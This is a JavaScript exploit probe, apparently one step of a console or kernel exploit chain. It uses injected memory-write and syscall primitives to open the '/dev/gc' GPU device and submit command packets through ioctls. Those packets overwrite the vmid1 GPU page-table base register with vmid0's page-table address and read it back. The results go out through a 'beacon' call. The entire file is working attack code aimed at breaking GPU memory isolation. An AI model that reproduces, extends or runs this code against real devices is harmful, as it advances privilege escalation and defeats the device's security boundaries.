// probe294 — program vmid1 PT base (0x28ed) = vmid0 PT (0x64de0005), then read
// it back via COPY_DATA. No GPU submission, no memory access -> no fault risk.
// R0: open
// R1: [frame SET_CONFIG_REG 0x28ed = 0x64de0005][close]
// R2: [frame COPY_DATA 0x28ed -> 0x226e][read 0x40108129]
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, FS = 0, FC = 0, ro = 0, C = 0, fd = -1, setr = -2, closer = -2, framer = -2, readr = -2, ptval = 0, e = -9;
function base(F) {
  for (let i = 0; i < 72; i++) write8(F + i, 0);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0); write32(F + 0x1c, 0); write32(F + 0, 0); write32(F + 0x44, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  FS = malloc(72); FC = malloc(72); ro = malloc(16); C = malloc(8);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  base(FS);
  write32(FS + 0x04, 0xc0016800); // SET_CONFIG_REG
  write32(FS + 0x08, 0x000008ed); // 0x28ed - 0x2000
  write32(FS + 0x0c, 0x64de0005); // vmid0 PT base | 5
  write32(FS + 0x10, 0xc0031000); // NOP count3 absorbs forced idx10
  base(FC);
  write32(FC + 0x04, 0x80000000);
  write32(FC + 0x08, 0xc0044000); // COPY_DATA
  write32(FC + 0x0c, 0x00000000);
  write32(FC + 0x10, 0x000028ed); // src
  write32(FC + 0x14, 0x00000000);
  write32(FC + 0x18, 0x0000226e); // dst
  write32(FC + 0x1c, 0x00000000);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, FS], tag: 'set' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, FC], tag: 'frameC' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { setr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); closer = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); }
  else {
    framer = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    readr = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
    ptval = Number((u64(ro) >> 8n) & 0xffffffffn);
  }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return R + 1 >= 3;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P294', `fd=${fd}|set=${setr}|close=${closer}|frameC=${framer}|read=${readr}|pt=${h(ptval)}|e${e}`);
}
